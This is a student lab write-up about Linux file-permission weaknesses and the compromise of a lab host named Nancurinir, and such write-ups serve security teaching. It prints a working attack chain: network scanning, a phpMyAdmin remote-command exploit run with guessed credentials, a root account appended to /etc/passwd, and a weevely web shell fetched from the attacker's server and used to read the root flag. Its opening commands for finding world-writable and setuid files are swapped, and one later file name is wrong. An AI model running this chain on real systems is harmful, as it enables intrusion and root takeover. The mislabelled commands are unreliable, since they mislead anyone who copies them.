# Linux File Permission Vulnerabilities
* File permission errors could be an easy way to further exploit a system
* The commands `ls -l` and `ls -la` can be useful for viewing files and their permission
* Users can also see the numerical value of permissions using the command `stat`
* The numbers for permissions correspond to the following: 
  * 4 = r (read) 2 = w (write) 1 = x (execute)
* A world writable file can be a major security threat, depending on the file
* If a file is world writable it means anyone can write to it.
* To find world writable files on a system run the following command:
  * `find / -perm -u=s -type f 2>/dev/null`
* Another permission vulnerability that can be taken advantage of is a suid program
* With a suid program, you can run commands as a different user, perhaps even the root user
* To find all suid files on the system run the command below
  * `find / -perm -0002 -type f -print 2>/dev/null`
* With these two commands, some useful information can be gathered from a system that could help when exploiting a system
# Exploiting Nancurinir
* Ran a Nmap scan on the network to find alive hosts then did nslookup to find Nancurinir
  * `nmap 10.0.5.0/24 -F`
  * `nslookup 10.0.5.32 10.0.5.22`
* Once I knew the IP of Nancurinir I ran a nmap scan directed at its IP and was looking for open ports and service versions
  * `nmap 10.0.5.32 -sV`
* There was a web server running on the target so I went to it in a browser to see what it was
* The initial landing page was a bio with just some text however, a phpmyadmin login could be accessed by adding /phpmyadmin to the end of the URL
![](https://i.imgur.com/SdqOlFq.png)
* With that login page in mind I made a word list using rsmangler and some words from the bio on the landing page
* Unfortunately rsmangler didn't find the password as it needed to be improved so I ended up getting that from the hint
* With the password, I took a guess that the username was gandalf and it was, this gave me access to the phpmyadmin portal
* Logging in itself wasn't that useful other than being able to find the versions of php, the database and the apache version
* I search exploit db for the phpmyadmin version and found [this exploit](https://www.exploit-db.com/exploits/50457) that allows for remote command execution
* The exploit used a python script and required a login for the phpmyadmin, which I now had
* I ran the exploit with the following command whith the id command and it returned the user that I was accessing and their information
  * python exploit.py 10.0.5.32 80 /phpmyadmin gandalf password "id"
* Now that I had command execution I could start trying to escalate to root
* Using the commands above I searched for suid programs and world-writable files
* There wasn't really anything for suid programs, however the /etc/passwd file was world-writable which was an easy way to escalate
* I used open SSL to create a password for the user I was going to create in the /etc/passwd file
  * `openssl passwd 1234`
* This generated a hash for the password 1234 that was going to be assigned to the new user
* Then I created the new user with the remote command execution by running the following
  * `echo gollum:iVRFcXUn9knFQ:0:0:root:/root:/bin/bash >> /etc/passwd`
* This created a new root user name gollum with a password of 1234
* Once that was created I tried switching users but was unsuccessful so I ended up generating a weevly script to pass to the web server so I could actually see errors and didn't have to type into the exploit everytime I wanted to run a command. To do so i ran the following
  * `weevely generate sec335 ring.php`
* Then I started a web server on my kali box so I could wget the php file on the target
  * `webfsd -F -p 8080`
  * `python exploit.py 10.0.5.32 80 /phpmyadmin gandalf password "wget http://10.0.99.118:8080/ring.php"`
* Now that the ring.php file was on the target I could get a shell into it with weevely
  * `weevely http://10.0.5.32/phpmyadmin/ring.php sec335`
* Once I was in I did some research on how to run commands as another user as simply switching to the gollum user was not working. I ended up running the following commands and was able to run commands as gollum
  * `echo 1234 >> pass.txt`
  * ```echo `cat pass.txt` | su - gollum -c "whoami"```
  * ```echo `cat pass` | su - gollum -c "cat root-flag.txt"```
* With these commands I was able to find I was indeed root and I could access the root flag. 
* The main thing to consider here is that the password needs to be echoed in before running su so that the password doesn't try to prompt. If the password does attempt to prompt it will just say authentication failure every time since you are not in an actual shell and rather a web shell.
![](https://i.imgur.com/eqrFUrF.png)
## Clean up
* I deleted all of the files I ended up creating, I also had a backup of the passwd file so I ran `cat passwd > /etc/passwd` this restored the passwd file to the original state. I then exited the weevely and deleted the weevely script through the phpmyadmin command execution `rm ring.php`
# Reflection
* I had quite a bit of trouble with this target when it came to getting the root compromise. I was able to find the PHPMyAdmin vulnerability relatively quickly and discover the passwd file permission misconfiguration. However, actually running a command as the user I made and echoed into the passwd file gave me some trouble, but I was able to figure it out after some googling. I also was not able to get the password for the PHPMyAdmin account with rsmangler as it had to be manually improved to accomplish this.
* As for vulnerability mitigation, the administrator should firstly change the password for the gandalf user to something that isn't a dictionary word that is also in the bio. Then PHPMyAdmin should be updated so that the service isn't vulnerable to remote command execution. Finally, the admin should change the permissions on the passwd file so that only root has access to the file.